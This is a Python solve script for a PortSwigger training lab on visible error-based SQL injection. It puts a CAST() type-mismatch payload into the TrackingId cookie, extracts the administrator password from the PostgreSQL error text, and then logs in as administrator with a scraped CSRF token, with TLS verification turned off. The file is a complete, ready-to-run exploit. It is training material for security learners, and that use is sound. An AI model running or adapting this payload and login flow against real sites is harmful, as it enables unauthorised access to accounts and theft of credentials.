#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Visible error-based SQL injection.

Injects a CAST() type mismatch into the TrackingId cookie to leak the
administrator's password from the PostgreSQL error message.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def extract_password(lab_host: str) -> str:
    payload = "' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--"
    cookies = {"TrackingId": payload, "session": "dummy"}

    resp = requests.get(f"https://{lab_host}/", cookies=cookies, verify=False)

    match = re.search(r'invalid input syntax for type integer: "([^"]+)"', resp.text)
    return match.group(1) if match else None


def login(lab_host: str, password: str) -> requests.Session:
    session = requests.Session()
    session.verify = False

    resp = session.get(f"https://{lab_host}/login")
    csrf = re.search(r'name="csrf" value="([^"]+)"', resp.text)
    csrf_token = csrf.group(1) if csrf else ""

    session.post(
        f"https://{lab_host}/login",
        data={"csrf": csrf_token, "username": "administrator", "password": password},
    )
    return session


def main():
    parser = argparse.ArgumentParser(
        description="Visible error-based SQLi — leak password via CAST() type mismatch"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    print("[*] Injecting CAST() payload into TrackingId cookie...")
    password = extract_password(args.lab_host)
    if not password:
        print("[-] Could not extract password from error message.")
        return

    print(f"[+] Administrator password: {password}")
    print("[*] Logging in as administrator...")
    login(args.lab_host, password)
    print("[+] Done — submit the solution in the browser.")


if __name__ == "__main__":
    main()
